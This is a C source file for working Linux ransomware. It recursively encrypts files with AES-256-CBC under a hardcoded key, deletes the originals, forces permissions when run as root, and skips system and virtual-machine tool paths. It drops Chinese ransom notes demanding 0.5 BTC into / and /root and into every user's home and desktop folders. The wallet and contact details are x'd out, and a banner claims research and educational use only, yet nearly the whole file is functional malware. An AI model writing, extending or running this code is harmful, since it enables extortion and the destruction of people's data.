#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <unistd.h>
#include <time.h>
#include <pwd.h>
#include <openssl/aes.h>
#include <openssl/rand.h>
#include <openssl/evp.h>

#define EXTENSION ".kxhaqwsx"
#define BUFFER_SIZE 4096
#define KEY_SIZE 32  
#define IV_SIZE 16   


static unsigned char key[KEY_SIZE] = {
    0x2b, 0x7e, 0x15, 0x16, 0x28, 0xae, 0xd2, 0xa6,
    0xab, 0xf7, 0x15, 0x88, 0x09, 0xcf, 0x4f, 0x3c,
    0x2b, 0x7e, 0x15, 0x16, 0x28, 0xae, 0xd2, 0xa6,
    0xab, 0xf7, 0x15, 0x88, 0x09, 0xcf, 0x4f, 0x3c
};

static unsigned char iv[IV_SIZE] = {
    0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
    0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f
};


void display_ransom_note(void);
void create_ransom_note_file(const char *filepath);
void create_ransom_note_files(void);


int is_encrypted(const char *filename) {
    const char *ext = strrchr(filename, '.');
    if (ext && strcmp(ext, EXTENSION) == 0) {
        return 1;
    }
    return 0;
}


int is_system_path(const char *filepath) {

    const char *system_paths[] = {
        
        "/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/",
        "/usr/local/bin/", "/usr/local/sbin/",
        
        "/lib/", "/lib64/", "/lib32/",
        "/usr/lib/", "/usr/lib64/", "/usr/lib32/",
        
        "/sys/", "/proc/", "/dev/",
        
        "/boot/",
        
        "/run/", "/var/run/",
        
        "/usr/share/fonts/", "/usr/local/share/fonts/",
        "/etc/fonts/",
        
        "/etc/pam.d/", "/etc/ssh/", "/etc/security/",
        "/etc/systemd/",
        
        "/usr/lib/vmware-tools/", "/usr/bin/vmware-tools/",
        "/opt/VBoxGuestAdditions/", "/usr/lib/VBoxGuestAdditions/",
        "/usr/libexec/qemu-ga/", "/usr/lib/qemu/",
        "/usr/share/vmware-tools/", "/usr/local/lib/vmware-tools/"
    };
    
    size_t paths_count = sizeof(system_paths) / sizeof(system_paths[0]);
    for (size_t i = 0; i < paths_count; i++) {
        if (strncmp(filepath, system_paths[i], strlen(system_paths[i])) == 0) {
            return 1;
        }
    }
    
    return 0;
}


int is_system_command(const char *filename) {
    const char *basename = strrchr(filename, '/');
    if (basename) {
        basename++;  
    } else {
        basename = filename;
    }
    
    
    const char *system_commands[] = {
        "cat", "ls", "cd", "pwd", "mkdir", "rm", "rmdir",
        "cp", "mv", "chmod", "chown", "chgrp",
        "grep", "find", "sed", "awk", "tar", "gzip",
        "bash", "sh", "zsh", "csh", "ksh",
        "vi", "vim", "nano", "emacs",
        "ssh", "scp", "rsync", "wget", "curl",
        "ps", "top", "kill", "killall", "pkill",
        "df", "du", "mount", "umount", "fdisk",
        "ifconfig", "ip", "netstat", "ss",
        "systemctl", "service", "init",
        "passwd", "su", "sudo", "useradd", "userdel",
        "cron", "at", "crontab",
        "gcc", "g++", "make", "cmake",
        "python", "python2", "python3", "perl", "ruby",
        "node", "npm", "java", "javac"
    };
    
    size_t commands_count = sizeof(system_commands) / sizeof(system_commands[0]);
    for (size_t i = 0; i < commands_count; i++) {
        if (strcmp(basename, system_commands[i]) == 0) {
            return 1;
        }
    }
    
    return 0;
}


int should_encrypt(const char *filepath, struct stat *statbuf) {
    
    if (is_encrypted(filepath)) {
        return 0;
    }
    
    
    const char *basename = strrchr(filepath, '/');
    if (basename) {
        basename++;  
    } else {
        basename = filepath;
    }
    if (strcmp(basename, "How to recover my data?.txt") == 0) {
        return 0;
    }
    
    
    const char *critical_files[] = {
        "/etc/passwd", "/etc/shadow", "/etc/group", "/etc/gshadow",
        "/etc/login.defs", "/etc/nsswitch.conf", "/etc/pam.conf"
    };
    size_t critical_count = sizeof(critical_files) / sizeof(critical_files[0]);
    for (size_t i = 0; i < critical_count; i++) {
        if (strcmp(filepath, critical_files[i]) == 0) {
            return 0;
        }
    }
    
    
    
    if (is_system_path(filepath)) {
        return 0;
    }
    
    
    
    const char *ext = strrchr(filepath, '.');
    if (ext) {
        const char *skip_extensions[] = {
            ".so", ".a", ".o", ".ko"  
        };
        size_t ext_count = sizeof(skip_extensions) / sizeof(skip_extensions[0]);
        for (size_t i = 0; i < ext_count; i++) {
            if (strcmp(ext, skip_extensions[i]) == 0) {
                return 0;
            }
        }
    }
    
    
    (void)statbuf;
    
    return 1;
}


int encrypt_file(const char *filepath) {
    FILE *infile, *outfile;
    char outpath[1024];
    unsigned char inbuf[BUFFER_SIZE];
    unsigned char outbuf[BUFFER_SIZE + EVP_CIPHER_block_size(EVP_aes_256_cbc())];
    int bytes_read, outlen, final_len;
    struct stat file_stat;
    mode_t original_mode = 0;
    int is_root = (geteuid() == 0);  
    
    EVP_CIPHER_CTX *ctx;
    
    
    if (stat(filepath, &file_stat) == -1) {
        return -1;  
    }
    
    
    if (is_root) {
        original_mode = file_stat.st_mode;  
        
        if (chmod(filepath, original_mode | S_IRUSR | S_IWUSR | S_IRGRP | S_IWGRP | S_IROTH | S_IWOTH) == -1) {
            
        }
    }
    
    
    snprintf(outpath, sizeof(outpath), "%s%s", filepath, EXTENSION);
    
    
    infile = fopen(filepath, "rb");
    if (!infile) {
        
        if (is_root && original_mode != 0) {
            chmod(filepath, original_mode);
        }
        return -1;
    }
    
    
    outfile = fopen(outpath, "wb");
    if (!outfile) {
        fclose(infile);
        perror("无法创建输出文件");
        return -1;
    }
    
    
    ctx = EVP_CIPHER_CTX_new();
    if (!ctx) {
        fclose(infile);
        fclose(outfile);
        return -1;
    }
    
    
    if (EVP_EncryptInit_ex(ctx, EVP_aes_256_cbc(), NULL, key, iv) != 1) {
        EVP_CIPHER_CTX_free(ctx);
        fclose(infile);
        fclose(outfile);
        
        if (is_root && original_mode != 0) {
            chmod(filepath, original_mode);
        }
        return -1;
    }
    
    
    while ((bytes_read = fread(inbuf, 1, BUFFER_SIZE, infile)) > 0) {
        if (EVP_EncryptUpdate(ctx, outbuf, &outlen, inbuf, bytes_read) != 1) {
            EVP_CIPHER_CTX_free(ctx);
            fclose(infile);
            fclose(outfile);
            unlink(outpath);
            
            if (is_root && original_mode != 0) {
                chmod(filepath, original_mode);
            }
            return -1;
        }
        fwrite(outbuf, 1, outlen, outfile);
    }
    
    
    if (EVP_EncryptFinal_ex(ctx, outbuf, &final_len) != 1) {
        EVP_CIPHER_CTX_free(ctx);
        fclose(infile);
        fclose(outfile);
        unlink(outpath);
        
        if (is_root && original_mode != 0) {
            chmod(filepath, original_mode);
        }
        return -1;
    }
    fwrite(outbuf, 1, final_len, outfile);
    
    
    EVP_CIPHER_CTX_free(ctx);
    fclose(infile);
    fclose(outfile);
    
    
    if (is_root && original_mode != 0) {
        
        chmod(filepath, 0666);
    }
    if (unlink(filepath) == -1 && is_root) {
        
        chmod(filepath, 0666);
        unlink(filepath);
    }
    
    printf("已加密: %s -> %s\n", filepath, outpath);
    return 0;
}


void encrypt_directory(const char *dirpath) {
    DIR *dir;
    struct dirent *entry;
    struct stat statbuf;
    char path[1024];
    
    if (!(dir = opendir(dirpath))) {
        return;
    }
    
    while ((entry = readdir(dir)) != NULL) {
        
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }
        
        snprintf(path, sizeof(path), "%s/%s", dirpath, entry->d_name);
        
        if (stat(path, &statbuf) == -1) {
            continue;
        }
        
        if (S_ISDIR(statbuf.st_mode)) {
            
            if (!is_system_path(path)) {
                encrypt_directory(path);
            }
        } else if (S_ISREG(statbuf.st_mode)) {
            
            if (should_encrypt(path, &statbuf)) {
                if (encrypt_file(path) != 0) {
                    
                }
            }
        }
    }
    
    closedir(dir);
}

int main(int argc, char *argv[]) {
    printf("========================================\n");
    printf("警告：此程序仅用于安全研究和教育目的\n");
    printf("请勿在未授权的系统上使用\n");
    printf("========================================\n\n");
    
    
    printf("正在创建勒索信文件...\n");
    create_ransom_note_files();
    
    if (argc < 2) {
        printf("用法: %s <目录或文件路径> [路径2] [路径3] ...\n", argv[0]);
        printf("示例: %s /tmp/test\n", argv[0]);
        printf("示例: %s /home /etc /root\n", argv[0]);
        return 1;
    }
    
    
    for (int arg_idx = 1; arg_idx < argc; arg_idx++) {
        struct stat statbuf;
        if (stat(argv[arg_idx], &statbuf) == -1) {
            fprintf(stderr, "警告: 无法访问路径 %s: ", argv[arg_idx]);
            perror("");
            continue;
        }
        
        if (S_ISDIR(statbuf.st_mode)) {
            printf("开始加密目录: %s\n", argv[arg_idx]);
            encrypt_directory(argv[arg_idx]);
        } else if (S_ISREG(statbuf.st_mode)) {
            if (should_encrypt(argv[arg_idx], &statbuf)) {
                printf("开始加密文件: %s\n", argv[arg_idx]);
                encrypt_file(argv[arg_idx]);
            } else {
                printf("文件已加密或不应加密: %s\n", argv[arg_idx]);
            }
        } else {
            printf("跳过不支持的文件类型: %s\n", argv[arg_idx]);
        }
    }
    
    
    display_ransom_note();
    
    return 0;
}


void display_ransom_note(void) {
    printf("\n");
    printf("╔════════════════════════════════════════════════════════════════╗\n");
    printf("║                                                                ║\n");
    printf("║                    ⚠️  警告：您的文件已被加密  ⚠️              ║\n");
    printf("║                                                                ║\n");
    printf("╚════════════════════════════════════════════════════════════════╝\n");
    printf("\n");
    printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    printf("\n");
    printf("您的所有重要文件都已被加密！\n");
    printf("\n");
    printf("发生了什么？\n");
    printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    printf("您的计算机上的所有文件都已被我们的加密算法加密。\n");
    printf("这包括您的文档、图片、视频、数据库和其他重要文件。\n");
    printf("\n");
    printf("您的文件扩展名已更改为: .kxhaqwsx\n");
    printf("\n");
    printf("如何恢复您的文件？\n");
    printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    printf("要恢复您的文件，您需要支付赎金。\n");
    printf("\n");
    printf("支付金额：0.5 BTC（比特币）\n");
    printf("\n");
    printf("支付方式：\n");
    printf("1. 将比特币发送到以下钱包地址：\n");
    printf("   xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n");
    printf("\n");
    printf("2. 支付完成后，请发送以下信息到我们的邮箱：\n");
    printf("   - 您的唯一ID（见下方）\n");
    printf("   - 支付交易哈希（TXID）\n");
    printf("   - 加密文件示例（1-2个文件名）\n");
    printf("\n");
    printf("联系邮箱：xxxxxxxxxxxxxxxx@xxxxxxxxxxxx.xxx\n");
    printf("\n");
    printf("您的唯一ID：");
    
    time_t t = time(NULL);
    printf("%08lX\n", (unsigned long)t);
    printf("\n");
    printf("重要警告：\n");
    printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    printf("⚠️  不要尝试自己解密文件！\n");
    printf("⚠️  不要修改加密文件的扩展名！\n");
    printf("⚠️  不要使用第三方解密工具！\n");
    printf("⚠️  这些操作可能导致您的文件永久丢失！\n");
    printf("\n");
    printf("时间限制：\n");
    printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    printf("您有 72 小时的时间支付赎金。\n");
    printf("超过时间限制，解密密钥将被永久删除，您的文件将无法恢复。\n");
    printf("\n");
    printf("我们使用强大的AES-256加密算法，没有我们的密钥，您的文件无法恢复。\n");
    printf("\n");
    printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    printf("\n");
    printf("请按照上述步骤操作以恢复您的文件。\n");
    printf("\n");
    printf("╔════════════════════════════════════════════════════════════════╗\n");
    printf("║                                                                ║\n");
    printf("║                     加密完成 - 文件已锁定                      ║\n");
    printf("║                                                                ║\n");
    printf("╚════════════════════════════════════════════════════════════════╝\n");
    printf("\n");
}


void create_ransom_note_file(const char *filepath) {
    FILE *fp;
    time_t t = time(NULL);
    
    fp = fopen(filepath, "w");
    if (!fp) {
        return;  
    }
    
    fprintf(fp, "╔════════════════════════════════════════════════════════════════╗\n");
    fprintf(fp, "║                                                                ║\n");
    fprintf(fp, "║                    ⚠️  警告：您的文件已被加密  ⚠️              ║\n");
    fprintf(fp, "║                                                                ║\n");
    fprintf(fp, "╚════════════════════════════════════════════════════════════════╝\n");
    fprintf(fp, "\n");
    fprintf(fp, "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    fprintf(fp, "\n");
    fprintf(fp, "您的所有重要文件都已被加密！\n");
    fprintf(fp, "\n");
    fprintf(fp, "发生了什么？\n");
    fprintf(fp, "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    fprintf(fp, "您的计算机上的所有文件都已被我们的加密算法加密。\n");
    fprintf(fp, "这包括您的文档、图片、视频、数据库和其他重要文件。\n");
    fprintf(fp, "\n");
    fprintf(fp, "您的文件扩展名已更改为: .kxhaqwsx\n");
    fprintf(fp, "\n");
    fprintf(fp, "如何恢复您的文件？\n");
    fprintf(fp, "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    fprintf(fp, "要恢复您的文件，您需要支付赎金。\n");
    fprintf(fp, "\n");
    fprintf(fp, "支付金额：0.5 BTC（比特币）\n");
    fprintf(fp, "\n");
    fprintf(fp, "支付方式：\n");
    fprintf(fp, "1. 将比特币发送到以下钱包地址：\n");
    fprintf(fp, "   xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\n");
    fprintf(fp, "\n");
    fprintf(fp, "2. 支付完成后，请发送以下信息到我们的邮箱：\n");
    fprintf(fp, "   - 您的唯一ID（见下方）\n");
    fprintf(fp, "   - 支付交易哈希（TXID）\n");
    fprintf(fp, "   - 加密文件示例（1-2个文件名）\n");
    fprintf(fp, "\n");
    fprintf(fp, "联系邮箱：xxxxxxxxxxxxxxxx@xxxxxxxxxxxx.xxx\n");
    fprintf(fp, "\n");
    fprintf(fp, "您的唯一ID：%08lX\n", (unsigned long)t);
    fprintf(fp, "\n");
    fprintf(fp, "重要警告：\n");
    fprintf(fp, "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    fprintf(fp, "⚠️  不要尝试自己解密文件！\n");
    fprintf(fp, "⚠️  不要修改加密文件的扩展名！\n");
    fprintf(fp, "⚠️  不要使用第三方解密工具！\n");
    fprintf(fp, "⚠️  这些操作可能导致您的文件永久丢失！\n");
    fprintf(fp, "\n");
    fprintf(fp, "时间限制：\n");
    fprintf(fp, "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    fprintf(fp, "您有 72 小时的时间支付赎金。\n");
    fprintf(fp, "超过时间限制，解密密钥将被永久删除，您的文件将无法恢复。\n");
    fprintf(fp, "\n");
    fprintf(fp, "我们使用强大的AES-256加密算法，没有我们的密钥，您的文件无法恢复。\n");
    fprintf(fp, "\n");
    fprintf(fp, "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n");
    fprintf(fp, "\n");
    fprintf(fp, "请按照上述步骤操作以恢复您的文件。\n");
    fprintf(fp, "\n");
    fprintf(fp, "╔════════════════════════════════════════════════════════════════╗\n");
    fprintf(fp, "║                                                                ║\n");
    fprintf(fp, "║                     加密完成 - 文件已锁定                      ║\n");
    fprintf(fp, "║                                                                ║\n");
    fprintf(fp, "╚════════════════════════════════════════════════════════════════╝\n");
    
    fclose(fp);
}


void create_ransom_note_files(void) {
    char filepath[1024];
    struct passwd *pwd;
    struct stat st;
    
    
    snprintf(filepath, sizeof(filepath), "/How to recover my data?.txt");
    create_ransom_note_file(filepath);
    
    
    snprintf(filepath, sizeof(filepath), "/root/How to recover my data?.txt");
    create_ransom_note_file(filepath);
    
    
    setpwent();  
    while ((pwd = getpwent()) != NULL) {
        
        if (pwd->pw_uid < 1000) {
            continue;
        }
        
        
        snprintf(filepath, sizeof(filepath), "%s/How to recover my data?.txt", pwd->pw_dir);
        create_ransom_note_file(filepath);
        
        
        snprintf(filepath, sizeof(filepath), "%s/Desktop/How to recover my data?.txt", pwd->pw_dir);
        
        char desktop_dir[1024];
        snprintf(desktop_dir, sizeof(desktop_dir), "%s/Desktop", pwd->pw_dir);
        if (stat(desktop_dir, &st) == 0 && S_ISDIR(st.st_mode)) {
            create_ransom_note_file(filepath);
        }
        
        
        snprintf(filepath, sizeof(filepath), "%s/桌面/How to recover my data?.txt", pwd->pw_dir);
        snprintf(desktop_dir, sizeof(desktop_dir), "%s/桌面", pwd->pw_dir);
        if (stat(desktop_dir, &st) == 0 && S_ISDIR(st.st_mode)) {
            create_ransom_note_file(filepath);
        }
    }
    endpwent();  
}

